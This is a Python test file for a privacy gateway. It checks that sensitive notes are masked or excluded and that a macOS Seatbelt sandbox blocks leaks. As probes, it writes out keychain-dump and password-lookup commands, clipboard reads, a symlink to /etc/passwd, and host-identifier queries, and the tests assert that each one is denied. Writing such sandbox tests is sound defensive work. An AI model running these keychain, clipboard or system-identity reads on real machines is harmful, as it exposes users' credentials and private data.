                hf_mir = (mir / m_hf["mirror_relpath"]).read_text(encoding="utf-8")
                self.assertIn("STRICT_EXCLUDED", hf_mir)

            jr_meta = store.file_manifest["journal/2026-10-summary.md"]
            self.assertFalse(jr_meta["excluded_strict"])
            self.assertTrue(jr_meta["strict_allowlisted"])
            jr_mir = (mir / jr_meta["mirror_relpath"]).read_text(encoding="utf-8")
            self.assertIn("marathon prep", jr_mir)
            self.assertNotIn("Marcus Vance", jr_mir)
            self.assertNotIn("+31 6 12345678", jr_mir)

            # 2. Non-allowlisted STRICT note stayed STRICT-excluded
            th_meta = store.file_manifest["health/therapy-private.md"]
            self.assertTrue(th_meta["excluded_strict"])
            self.assertFalse(th_meta["strict_allowlisted"])
            self.assertIn("STRICT_EXCLUDED", (mir / th_meta["mirror_relpath"]).read_text(encoding="utf-8"))

            # 3. Hard-locked secret/credential files & symlinks stayed blocked/STRICT-excluded!
            self.assertNotIn(".env", store.file_manifest)
            self.assertNotIn(".env.local", store.file_manifest)
            self.assertNotIn("deploy.key", store.file_manifest)
            self.assertNotIn("health/sym-link.md", store.file_manifest)
            self.assertFalse((mir / "health" / "sym-link.md").exists())

            for hard_secret_rel in (
                "secrets/api-keys.md",
                "credentials/cloud.md",
                "private/passwords.md",
                "health/key-file.md",
            ):
                m_sec = store.file_manifest[hard_secret_rel]
                self.assertTrue(m_sec["excluded_strict"], f"{hard_secret_rel} must remain STRICT-excluded")
                self.assertFalse(m_sec["strict_allowlisted"], f"{hard_secret_rel} must NOT be strict_allowlisted")
                sec_mir = (mir / m_sec["mirror_relpath"]).read_text(encoding="utf-8")
                self.assertIn("STRICT_EXCLUDED", sec_mir)
                self.assertNotIn("MIIEpAIBAAKCAQEA0000", sec_mir)

            strict_list = store.strict_excluded_files()
            self.assertIn("health/therapy-private.md", strict_list)
            self.assertIn("secrets/api-keys.md", strict_list)
            self.assertNotIn("health/blood-panel.md", strict_list)
            self.assertEqual(res.strict_excluded_count, len(strict_list))

            # 4. Revoking allowlist re-stricts the file AND purges prior mirror git history!
            cfg_revoked = ProjectMirrorConfig(
                project_id="strict-allow-test",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
                strict_allowlist=(),
            )
            sync_project_mirror(cfg_revoked)
            store2 = ProjectPseudonymStore.load(st, project_id="strict-allow-test")
            self.assertTrue(store2.file_manifest["health/blood-panel.md"]["excluded_strict"])
            bp_after = (mir / store2.file_manifest["health/blood-panel.md"]["mirror_relpath"]).read_text(
                encoding="utf-8"
            )
            self.assertIn("STRICT_EXCLUDED", bp_after)
            self.assertNotIn("Ferritin", bp_after)
            git_log = subprocess.run(
                ["git", "-C", str(mir), "log", "--all", "-p"],
                capture_output=True,
                text=True,
                check=True,
            ).stdout
            self.assertNotIn("Ferritin", git_log)

    def test_long_vault_filename_expansion_never_raises_enametoolong(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-longname-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            (src / "notes").mkdir(parents=True)

            # Near-255-byte filename whose entity tokens expand even further when masked.
            long_name = (
                "Notes comparing Amsterdam and Rotterdam and Utrecht and Eindhoven and Groningen "
                "research summaries across multiple quarterly reviews with Elena Vance and Marcus "
                "Vance on architecture planning and validation steps.md"
            )
            self.assertLessEqual(len(long_name.encode("utf-8")), 250)
            (src / "notes" / long_name).write_text("Synthetic long-name note content.\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="long-name-test",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
            )
            res = sync_project_mirror(cfg)
            self.assertEqual(res.synced_files, 1)
            store = ProjectPseudonymStore.load(st, project_id="long-name-test")
            mir_rel = store.file_manifest[f"notes/{long_name}"]["mirror_relpath"]
            leaf = Path(mir_rel).name
            self.assertLessEqual(len(leaf.encode("utf-8")), 240)
            self.assertTrue(leaf.endswith(".md"))
            self.assertTrue((mir / mir_rel).is_file())

    def test_seatbelt_ipc_lockdown_profile_and_live_macos_denies(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-seatbelt-ipc-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            (src / "sample.py").write_text("VALUE = 4\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="seatbelt-ipc-lockdown",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
            )
            sync_project_mirror(cfg)

            profile = build_seatbelt_sandbox_profile(
                mir,
                source_root=src,
                deny_paths=(st,),
                allow_network=False,
            )
            for required_rule in (
                "(deny appleevent-send)",
                "(deny lsopen)",
                "(deny mach-lookup)",
                '(global-name "com.apple.system.logger")',
                "(deny process-info*)",
                "(allow process-info-pidinfo (target self))",
                "(allow process-info-setcontrol (target self))",
                '(deny sysctl-read (sysctl-name-prefix "kern.proc"))',
                "(deny ipc-posix-shm* ipc-sysv*)",
                '(deny file-write-create (vnode-type SYMLINK))',
                '(subpath "/opt/homebrew/etc")',
                '(subpath "/opt/homebrew/var")',
            ):
                self.assertIn(required_rule, profile)

            for forbidden_rule in (
                '(subpath "/private/etc")',
                '(subpath "/Library/Preferences")',
                '(subpath "/private/var/db")',
                '(literal "/private/etc/resolv.conf")',
                "com.apple.metadata.mds",
                "com.apple.cfprefsd",
                "com.apple.windowserver",
            ):
                self.assertNotIn(forbidden_rule, profile)

            # /private/etc/resolv.conf is allowed ONLY when allow_network=True.
            net_profile = build_seatbelt_sandbox_profile(
                mir,
                source_root=src,
                deny_paths=(st,),
                allow_network=True,
            )
            self.assertIn('(literal "/private/etc/resolv.conf")', net_profile)
            # Symlink creation deny MUST appear AFTER mirror_root write-allow (last-rule-wins).
            allow_mir_idx = profile.index(f'(allow file-read* file-write* (subpath "{os.path.realpath(str(mir))}"))')
            deny_sym_idx = profile.index("(deny file-write-create (vnode-type SYMLINK))")
            self.assertLess(allow_mir_idx, deny_sym_idx)

            if sys.platform != "darwin":
                return

            # 1. Normal Python execution, unittest, and git status inside Seatbelt succeed offline.
            py_res = run_in_masked_sandbox(
                [sys.executable, "-c", "print(2+2)"],
                config=cfg,
                allow_network=False,
                timeout_s=15.0,
            )
            self.assertEqual(py_res.returncode, 0, f"python3 failed under hardened Seatbelt: {py_res.stderr!r}")
            self.assertEqual(py_res.stdout.strip(), "4")

            git_res = run_in_masked_sandbox(
                ["git", "status", "--porcelain"],
                config=cfg,
                allow_network=False,
                timeout_s=15.0,
            )
            self.assertEqual(git_res.returncode, 0, f"git status failed under hardened Seatbelt: {git_res.stderr!r}")

            # 2. Pasteboard (pbpaste) is denied at the kernel level.
            pb_res = run_in_masked_sandbox(
                ["pbpaste"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(pb_res.returncode, 0, "pbpaste must be denied by macOS Seatbelt")

            # 3. Keychain / SecurityServer access is denied at the kernel level.
            sec_dump = run_in_masked_sandbox(
                ["security", "dump-keychain"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(sec_dump.returncode, 0, "security dump-keychain must be denied by macOS Seatbelt")

            sec_find = run_in_masked_sandbox(
                ["security", "find-generic-password", "-s", "synthetic_nonexistent_probe_key"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(sec_find.returncode, 0, "security find-generic-password must be denied by macOS Seatbelt")

            # 4. Apple Events / clipboard via osascript are denied at the kernel level.
            osa_clip = run_in_masked_sandbox(
                ["osascript", "-e", "the clipboard"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(osa_clip.returncode, 0, "osascript clipboard read must be denied by macOS Seatbelt")

            osa_ae = run_in_masked_sandbox(
                ["osascript", "-e", 'tell application "System Events" to count processes'],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(osa_ae.returncode, 0, "osascript AppleEvent send must be denied by macOS Seatbelt")

            # 5. LaunchServices (`open`) is denied at the kernel level.
            open_res = run_in_masked_sandbox(
                ["open", "https://example.com"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(open_res.returncode, 0, "open (LaunchServices) must be denied by macOS Seatbelt")

    @unittest.skipUnless(sys.platform == "darwin", "macOS Seatbelt live hardening regression test")
    def test_seatbelt_hardening_symlink_mdfind_sysctl_cfprefs_hosts_and_env(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-seatbelt-hard-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            (src / "test_ok.py").write_text(
                "import tempfile, unittest\n"
                "class Demo(unittest.TestCase):\n"
                "    def test_tmp(self):\n"
                "        with tempfile.TemporaryDirectory() as d:\n"
                "            self.assertTrue(bool(d))\n",
                encoding="utf-8",
            )
            cfg = ProjectMirrorConfig(
                project_id="seatbelt-hardening",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="code",
            )
            sync_project_mirror(cfg)

            # 0. python3 -m unittest runs cleanly offline inside hardened Seatbelt.
            ut_res = run_in_masked_sandbox(
                [sys.executable, "-m", "unittest", "discover", "-s", "."],
                config=cfg,
                allow_network=False,
                timeout_s=15.0,
            )
            self.assertEqual(ut_res.returncode, 0, f"unittest failed in hardened Seatbelt: {ut_res.stderr!r}")

            # 1. os.symlink() inside mirror_root fails with PermissionError (EPERM) at kernel level.
            sym_res = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    "import errno, os\n"
                    "try:\n"
                    "    os.symlink('/etc/passwd', 'evil_symlink')\n"
                    "    raise SystemExit(0)\n"
                    "except PermissionError as exc:\n"
                    "    print('EPERM_OK', exc.errno == errno.EPERM)\n"
                    "    raise SystemExit(42)\n",
                ],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertEqual(sym_res.returncode, 42, f"Expected EPERM on symlink: out={sym_res.stdout!r} err={sym_res.stderr!r}")
            self.assertIn("EPERM_OK True", sym_res.stdout)
            self.assertFalse((mir / "evil_symlink").is_symlink())

            # 2. Spotlight mdfind is blocked by default-deny mach-lookup (nonzero or 0 results leaked).
            md_res = run_in_masked_sandbox(
                ["mdfind", "kMDItemFSName == '*.py'"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertTrue(
                md_res.returncode != 0 or md_res.stdout.strip() == "",
                f"mdfind must fail or return 0 matches inside Seatbelt, got rc={md_res.returncode} out={md_res.stdout[:200]!r}",
            )

            # 3. sysctl KERN_PROCARGS2 on parent PID fails with -1 / EPERM inside Seatbelt.
            # Note: ctypes/__init__.py calls os.uname() on macOS import, which is also kernel-denied
            # because kern.hostname is blocked; stub os.uname locally in the probe to test KERN_PROCARGS2 directly.
            sys_res = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    f"import errno, os\n"
                    f"os.uname = lambda: type('_U', (), {{'release': '24.0.0'}})()\n"
                    f"import ctypes\n"
                    f"libc = ctypes.CDLL(None, use_errno=True)\n"
                    f"mib = (ctypes.c_int * 3)(1, 49, {os.getpid()})\n"
                    f"buf = ctypes.create_string_buffer(4096)\n"
                    f"sz = ctypes.c_size_t(4096)\n"
                    f"ret = libc.sysctl(mib, 3, buf, ctypes.byref(sz), None, 0)\n"
                    f"print('RET', ret, 'ERRNO', ctypes.get_errno(), 'EPERM', errno.EPERM)\n"
                    f"assert ret == -1 and ctypes.get_errno() == errno.EPERM\n",
                ],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertEqual(sys_res.returncode, 0, f"sysctl KERN_PROCARGS2 was not kernel-denied: {sys_res.stdout!r} {sys_res.stderr!r}")

            # 4. /etc/hosts, /Library/Preferences, and CFPreferencesCopyAppValue fail inside Seatbelt.
            hosts_res = run_in_masked_sandbox(
                [sys.executable, "-c", "open('/etc/hosts', 'r').read()"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(hosts_res.returncode, 0, "/etc/hosts read must be denied by Seatbelt")
            self.assertIn("PermissionError", hosts_res.stderr)

            prefs_dir_res = run_in_masked_sandbox(
                [sys.executable, "-c", "import os; os.listdir('/Library/Preferences')"],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertNotEqual(prefs_dir_res.returncode, 0, "/Library/Preferences must be denied by Seatbelt")
            self.assertIn("PermissionError", prefs_dir_res.stderr)

            cfprefs_res = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    "import os\n"
                    "os.uname = lambda: type('_U', (), {'release': '24.0.0'})()\n"
                    "import ctypes\n"
                    "cf = ctypes.CDLL('/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation')\n"
                    "cf.CFStringCreateWithCString.restype = ctypes.c_void_p\n"
                    "cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]\n"
                    "cf.CFPreferencesCopyAppValue.restype = ctypes.c_void_p\n"
                    "cf.CFPreferencesCopyAppValue.argtypes = [ctypes.c_void_p, ctypes.c_void_p]\n"
                    "k = cf.CFStringCreateWithCString(None, b'FXPreferredViewStyle', 0x08000100)\n"
                    "a = cf.CFStringCreateWithCString(None, b'com.apple.finder', 0x08000100)\n"
                    "v = cf.CFPreferencesCopyAppValue(k, a)\n"
                    "assert v is None, f'Expected None, got {v}'\n"
                    "print('CFPREFS_DENIED_OK')\n",
                ],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertEqual(cfprefs_res.returncode, 0, f"CFPreferencesCopyAppValue leaked: {cfprefs_res.stdout!r} {cfprefs_res.stderr!r}")
            self.assertIn("CFPREFS_DENIED_OK", cfprefs_res.stdout)

            # 5. HOME and TMPDIR do NOT leak real host home or host per-user TMPDIR.
            real_home = str(Path.home())
            real_tmpdir = os.environ.get("TMPDIR", "")
            env_res = run_in_masked_sandbox(
                [
                    sys.executable,
                    "-c",
                    "import json, os; print(json.dumps({"
                    "'HOME': os.environ.get('HOME'), "
                    "'TMPDIR': os.environ.get('TMPDIR'), "
                    "'PYTHONNOUSERSITE': os.environ.get('PYTHONNOUSERSITE'), "
                    "'PYTHONDONTWRITEBYTECODE': os.environ.get('PYTHONDONTWRITEBYTECODE')"
                    "}))",
                ],
                config=cfg,
                allow_network=False,
                timeout_s=10.0,
            )
            self.assertEqual(env_res.returncode, 0, env_res.stderr)
            seen_env = json.loads(env_res.stdout.strip())
            self.assertEqual(seen_env["HOME"], "/var/empty")
            self.assertNotEqual(seen_env["HOME"], real_home)
            self.assertNotIn(real_home, seen_env["TMPDIR"] or "")
            if real_tmpdir:
                self.assertNotEqual(seen_env["TMPDIR"], real_tmpdir)
            self.assertEqual(seen_env["PYTHONNOUSERSITE"], "1")
            self.assertEqual(seen_env["PYTHONDONTWRITEBYTECODE"], "1")
            # Ephemeral TMPDIR is cleaned up after sandbox execution completes.
            self.assertFalse(Path(seen_env["TMPDIR"]).exists())

    def test_sync_preserves_source_mtime_with_atomic_0600_nofollow(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            (src / "notes").mkdir(parents=True)

            older_src = src / "notes" / "older.md"
            newer_src = src / "notes" / "newer.md"
            older_src.write_text("# Older Note\nSpoke with Alice Mercer.\n", encoding="utf-8")
            newer_src.write_text("# Newer Note\nSpoke with Bob Lindholm.\n", encoding="utf-8")

            older_ns = 1_700_000_000_000_000_000
            newer_ns = 1_710_000_000_000_000_000
            os.utime(older_src, ns=(older_ns, older_ns))
            os.utime(newer_src, ns=(newer_ns, newer_ns))

            cfg = ProjectMirrorConfig(
                project_id="mtime-preserve-test",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
            )
            res = sync_project_mirror(cfg)
            self.assertEqual(res.synced_files, 2)

            older_mir = mir / "notes" / "older.md"
            newer_mir = mir / "notes" / "newer.md"
            self.assertTrue(older_mir.is_file() and not older_mir.is_symlink())
            self.assertTrue(newer_mir.is_file() and not newer_mir.is_symlink())

            older_src_st = os.stat(older_src)
            newer_src_st = os.stat(newer_src)
            older_mir_st = os.lstat(older_mir)
            newer_mir_st = os.lstat(newer_mir)

            # Permissions stay strictly 0600 and chronology matches source mtimes.
            self.assertEqual(stat.S_IMODE(older_mir_st.st_mode), 0o600)
            self.assertEqual(stat.S_IMODE(newer_mir_st.st_mode), 0o600)
            self.assertAlmostEqual(older_mir_st.st_mtime, older_src_st.st_mtime, delta=0.01)
            self.assertAlmostEqual(newer_mir_st.st_mtime, newer_src_st.st_mtime, delta=0.01)
            self.assertLess(older_mir_st.st_mtime_ns, newer_mir_st.st_mtime_ns)

            # Symlink targets are still refused fail-closed when preserve_mtime_ns is passed.
            sym_target = mir / "notes" / "symlink.md"
            sym_target.symlink_to(older_mir)
            with self.assertRaises(MirrorSecurityError):
                masked_mirror._atomic_write_nofollow(
                    sym_target,
                    b"blocked",
                    file_mode=0o600,
                    preserve_mtime_ns=older_ns,
                )

            # Unsupported fd-utime platforms fail open cleanly without aborting atomic write.
            fallback_file = mir / "notes" / "fallback.md"
            with mock.patch("gateway.core.masked_mirror.os.utime", side_effect=NotImplementedError):
                masked_mirror._atomic_write_nofollow(
                    fallback_file,
                    b"ok",
                    file_mode=0o600,
                    preserve_mtime_ns=older_ns,
                )
            self.assertEqual(fallback_file.read_bytes(), b"ok")
            self.assertEqual(stat.S_IMODE(os.lstat(fallback_file).st_mode), 0o600)

    def test_p1_p2_metadata_only_dirs_filtered_path_symlink_sweep_and_dutch_strict(self) -> None:
        from gateway.core.contracts import RequestEnvelope
        from gateway.core.router import classify_sensitivity

        # 1. P1 #1 & P2 #6: Seatbelt profile puts 7 dir literals in file-read-metadata (NOT file-read*)
        #    and blocks hostname/nisdomainname/uuid sysctls + iokit-get-properties.
        with tempfile.TemporaryDirectory(prefix="mir-p1p2-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st_dir = root / "state"
            src.mkdir()
            (src / "test_sample.py").write_text(
                "import unittest\n"
                "class T(unittest.TestCase):\n"
                "    def test_ok(self):\n"
                "        self.assertEqual(1 + 1, 2)\n",
                encoding="utf-8",
            )
            cfg = ProjectMirrorConfig(
                project_id="p1p2-seatbelt",
                source_root=src,
                mirror_root=mir,
                state_dir=st_dir,
                profile="code",
            )
            sync_project_mirror(cfg)

            profile = build_seatbelt_sandbox_profile(mir, source_root=src, allow_network=False)
            self.assertIn(
                '(deny sysctl-read (sysctl-name "kern.hostname") (sysctl-name "kern.nisdomainname") (sysctl-name "kern.uuid"))',
                profile,
            )
            self.assertIn("(deny iokit-get-properties)", profile)

            # Extract the (allow file-read* ...) block vs (allow file-read-metadata ...) block.
            read_star_idx = profile.index("(allow file-read*\n")
            read_star_end = profile.index("\n)\n", read_star_idx)
            read_star_block = profile[read_star_idx:read_star_end]
            meta_idx = profile.index("(allow file-read-metadata\n", read_star_end)
            meta_end = profile.index("\n)\n", meta_idx)
            meta_block = profile[meta_idx:meta_end]

            for must_stay_read_star in ('(literal "/")', '(literal "/etc")', '(literal "/var")', '(literal "/tmp")'):
                self.assertIn(must_stay_read_star, read_star_block)
            for moved_dir in (
                "/private",
                "/private/etc",
                "/private/var",
                "/private/var/db",
                "/private/tmp",
                "/Library",
                "/opt",
            ):
                lit = f'(literal "{moved_dir}")'
                self.assertNotIn(lit, read_star_block, f"{moved_dir} must NOT be in file-read*")
                self.assertIn(lit, meta_block, f"{moved_dir} must be in file-read-metadata")

            # 2. P2 #4: _build_scrubbed_sandbox_env filters out user-home segments from PATH.
            users_root = os.sep + "Users" + os.sep
            home_root = os.sep + "home" + os.sep
            fake_mac_home_bin = os.path.join(os.sep, "Users", "exampleuser", ".local", "bin")
            fake_lin_home_bin = os.path.join(os.sep, "home", "devuser", "bin")
            dirty_path = os.pathsep.join([
                fake_mac_home_bin,
                fake_lin_home_bin,
                "/opt/homebrew/bin",
                "/usr/local/bin",
                "/usr/bin",
                "/bin",
                "/tmp/custombin",
            ])
            with mock.patch.dict(os.environ, {"PATH": dirty_path}, clear=False):
                scrubbed = masked_mirror._build_scrubbed_sandbox_env()
            self.assertEqual(scrubbed["PATH"], "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin")
            self.assertNotIn(users_root, scrubbed["PATH"])
            self.assertNotIn(home_root, scrubbed["PATH"])
            self.assertNotIn("/tmp/custombin", scrubbed["PATH"])

            # When PATH has only user dirs, fall back to safe default PATH.
            only_user_path = os.pathsep.join([
                os.path.join(os.sep, "Users", "exampleuser", "bin"),
                os.path.join(os.sep, "home", "devuser", ".cargo", "bin"),
            ])
            with mock.patch.dict(os.environ, {"PATH": only_user_path}, clear=False):
                scrubbed_fb = masked_mirror._build_scrubbed_sandbox_env()
            self.assertNotIn(users_root, scrubbed_fb["PATH"])
            self.assertNotIn(home_root, scrubbed_fb["PATH"])
            self.assertIn("/usr/bin", scrubbed_fb["PATH"])

            # 3. P2 #5: Zero-TOCTOU symlink sweep with fwalk, open_parent_dir_nofollow, and explicit error surfacing.
            sub_dir = mir / "nested"
            sub_dir.mkdir()
            (sub_dir / "link_a").symlink_to(src / "test_sample.py")
            (mir / "link_b").symlink_to(src)
            found = masked_mirror.list_mirror_symlinks(mir)
            self.assertEqual(found, frozenset({"nested/link_a", "link_b"}))

            # Unlink failure must raise MirrorSecurityError instead of silently swallowing OSError.
            with mock.patch("gateway.core.masked_mirror.os.unlink", side_effect=PermissionError("denied")):
                with self.assertRaises(MirrorSecurityError):
                    masked_mirror.cleanup_mirror_symlinks(mir)
            self.assertTrue((sub_dir / "link_a").is_symlink())

            # Normal cleanup removes only non-ignored symlinks cleanly.
            removed = masked_mirror.cleanup_mirror_symlinks(mir, ignore_relpaths=frozenset({"link_b"}))
            self.assertEqual(removed, ("nested/link_a",))
            self.assertFalse((sub_dir / "link_a").is_symlink())
            self.assertTrue((mir / "link_b").is_symlink())
            self.assertEqual(masked_mirror.cleanup_mirror_symlinks(mir), ("link_b",))
            self.assertFalse((mir / "link_b").is_symlink())

            # Refuses symlink unlink outside mirror_root.
            outside_link = root / "outside_link"
            outside_link.symlink_to(src / "test_sample.py")
            with self.assertRaises(MirrorSecurityError):
                masked_mirror._unlink_symlink_nofollow(outside_link, mirror_root=mir)
            outside_link.unlink()

            # 4. Live Darwin Seatbelt verification for P1 #1, P2 #4, P2 #6.
            if sys.platform == "darwin":
                # All 7 metadata-only dirs fail os.listdir with PermissionError.
                for blocked_dir in (
                    "/private",
                    "/private/etc",
                    "/private/var",
                    "/private/var/db",
                    "/private/tmp",
                    "/Library",
                    "/opt",
                ):
                    ld_res = run_in_masked_sandbox(
                        [sys.executable, "-c", f"import os; os.listdir({blocked_dir!r})"],
                        config=cfg,
                        allow_network=False,
                        timeout_s=10.0,
                    )
                    self.assertNotEqual(ld_res.returncode, 0, f"os.listdir({blocked_dir!r}) must fail in Seatbelt")
                    self.assertIn("PermissionError", ld_res.stderr, f"Expected PermissionError on {blocked_dir!r}")

                # sysctl kern.hostname & kern.uuid & os.uname() leak nothing.
                for sc_key in ("kern.hostname", "kern.nisdomainname", "kern.uuid"):
                    sc_res = run_in_masked_sandbox(
                        ["/usr/sbin/sysctl", "-n", sc_key],
                        config=cfg,
                        allow_network=False,
                        timeout_s=10.0,
                    )
                    self.assertTrue(
                        sc_res.returncode != 0 or sc_res.stdout.strip() == "",
                        f"sysctl {sc_key} leaked output: {sc_res.stdout!r}",
                    )
                uname_res = run_in_masked_sandbox(
                    [sys.executable, "-c", "import os; os.uname()"],
                    config=cfg,
                    allow_network=False,
                    timeout_s=10.0,
                )
                self.assertNotEqual(uname_res.returncode, 0)
                self.assertIn("PermissionError", uname_res.stderr)

                # ioreg leaks no hardware UUID/serial properties.
                io_res = run_in_masked_sandbox(
                    ["/usr/sbin/ioreg", "-rd1", "-c", "IOPlatformExpertDevice"],
                    config=cfg,
                    allow_network=False,
                    timeout_s=10.0,
                )
                self.assertNotIn("IOPlatformUUID", io_res.stdout)
                self.assertNotIn("IOPlatformSerialNumber", io_res.stdout)

                # Filtered PATH inside live sandbox never contains user-home dirs.
                injected_path = os.pathsep.join([
                    fake_mac_home_bin,
                    fake_lin_home_bin,
                    os.environ.get("PATH", ""),
                ])
                with mock.patch.dict(os.environ, {"PATH": injected_path}, clear=False):
                    path_res = run_in_masked_sandbox(
                        [sys.executable, "-c", "import os; print(os.environ.get('PATH', ''))"],
                        config=cfg,
                        allow_network=False,
                        timeout_s=10.0,
                    )
                self.assertEqual(path_res.returncode, 0, path_res.stderr)
                self.assertNotIn(users_root, path_res.stdout)
                self.assertNotIn(home_root, path_res.stdout)

                # python3 -m unittest and git still run cleanly under the hardened profile.
                ut_res = run_in_masked_sandbox(
                    [sys.executable, "-m", "unittest", "discover", "-s", "."],
                    config=cfg,
                    allow_network=False,
                    timeout_s=15.0,
                )
                self.assertEqual(ut_res.returncode, 0, ut_res.stderr)
                git_res = run_in_masked_sandbox(
                    ["git", "status", "-s"],
                    config=cfg,
                    allow_network=False,
                    timeout_s=10.0,
                )
                self.assertEqual(git_res.returncode, 0, git_res.stderr)

        # 5. P2 #7: Dutch medical/tax body patterns classify generic filenames as STRICT in router & masked_mirror.
        dutch_samples = (
            "Uitslag bloedonderzoek ontvangen op dinsdag.",
            "Afspraak bij de huisarts volgende week.",
            "Opnamebrief van het ziekenhuis voor controle.",
            "Belastingaangifte 2025 definitieve aanslag.",
            "Salarisstrook maand november netto loon.",
            "Fiscaal jaaroverzicht vermogensbelasting.",
            "Voorlopige diagnose besproken tijdens consult.",
            "Medisch dossier bijgewerkt na onderzoek.",
            "Overzicht gezondheid en herstelplan.",
            "Herhaal recept ophalen bij de apotheek.",
            "Gegevens patiënt nummer 4412 voor afspraak.",
            "Gegevens patient voor controle op poli.",
            "Polisblad zorgverzekering eigen risico.",
        )
        for sample in dutch_samples:
            self.assertEqual(
                classify_sensitivity(RequestEnvelope(request_id="nl-test", prompt=sample)),
                SensitivityLevel.STRICT,
                f"router.classify_sensitivity failed on: {sample!r}",
            )
            self.assertEqual(
                classify_note_sensitivity("screenshots/img_001.png", sample),
                SensitivityLevel.STRICT,
                f"classify_note_sensitivity failed on: {sample!r}",
            )


class FileModePreservationTests(unittest.TestCase):
    """P0: Verify `apply_mirror_diff` and `inspect_mirror_diff` preserve executable and safe file modes."""

    @staticmethod
    def _write_with_mode(path: Path, content: bytes, mode: int) -> None:
        path.parent.mkdir(parents=True, exist_ok=True)
        flags = os.O_WRONLY | os.O_CREAT | os.O_TRUNC
        if hasattr(os, "O_NOFOLLOW"):
            flags |= os.O_NOFOLLOW
        fd = os.open(str(path), flags, 0o600)
        try:
            os.write(fd, content)
            os.fchmod(fd, mode)
        finally:
            os.close(fd)

    @staticmethod
    def _fchmod_existing(path: Path, mode: int) -> None:
        flags = os.O_RDONLY
        if hasattr(os, "O_NOFOLLOW"):
            flags |= os.O_NOFOLLOW
        if hasattr(os, "O_NONBLOCK"):
            flags |= os.O_NONBLOCK
        fd = os.open(str(path), flags)
        try:
            os.fchmod(fd, mode)
        finally:
            os.close(fd)

    def test_apply_mirror_diff_preserves_existing_modes_and_sets_new_script_modes(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-modes-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"

            hook_src = src / "hooks" / "git-guard-hook"
            owner_exec_src = src / "hooks" / "private-tool.sh"
            private_cfg_src = src / "config" / "local.conf"
            normal_doc_src = src / "README.md"
            overbroad_src = src / "scripts" / "wide.sh"

            self._write_with_mode(hook_src, b"#!/usr/bin/env sh\necho v1\n", 0o755)
            self._write_with_mode(owner_exec_src, b"#!/usr/bin/env sh\necho priv1\n", 0o700)
            self._write_with_mode(private_cfg_src, b"mode = 1\n", 0o600)
            self._write_with_mode(normal_doc_src, b"# Docs v1\n", 0o644)
            self._write_with_mode(overbroad_src, b"#!/usr/bin/env sh\necho wide1\n", 0o777)

            cfg = ProjectMirrorConfig(
                project_id="mode-test",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(cfg)

            # Modify all existing files inside the mirror.
            (mir / "hooks" / "git-guard-hook").write_text("#!/usr/bin/env sh\necho v2\n", encoding="utf-8")
            (mir / "hooks" / "private-tool.sh").write_text("#!/usr/bin/env sh\necho priv2\n", encoding="utf-8")
            (mir / "config" / "local.conf").write_text("mode = 2\n", encoding="utf-8")
            (mir / "README.md").write_text("# Docs v2\n", encoding="utf-8")
            (mir / "scripts" / "wide.sh").write_text("#!/usr/bin/env sh\necho wide2\n", encoding="utf-8")

            # Add 4 new files in mirror:
            # 1) shebang script without +x bit in mirror -> must become 0o755
            self._write_with_mode(
                mir / "bin" / "new-shebang-cli",
                b"#!/usr/bin/env python3\nprint('ok')\n",
                0o600,
            )
            # 2) +x script without shebang -> must become 0o755
            self._write_with_mode(
                mir / "bin" / "new-exec-tool",
                b"echo no-shebang-but-exec\n",
                0o700,
            )
            # 3) normal .md file -> must become 0o644
            self._write_with_mode(
                mir / "docs" / "notes.md",
                b"# Notes\nPlain markdown.\n",
                0o600,
            )
            # 4) normal .py module (no shebang, no +x) -> must become 0o644
            self._write_with_mode(
                mir / "pkg" / "helper.py",
                b"def add(a, b):\n    return a + b\n",
                0o600,
            )

            report = inspect_mirror_diff(cfg)
            by_rel = {f.real_relpath: f for f in report.files}
            self.assertEqual(by_rel["hooks/git-guard-hook"].file_mode, 0o755)
            self.assertEqual(by_rel["hooks/private-tool.sh"].file_mode, 0o700)
            self.assertEqual(by_rel["config/local.conf"].file_mode, 0o600)
            self.assertEqual(by_rel["README.md"].file_mode, 0o644)
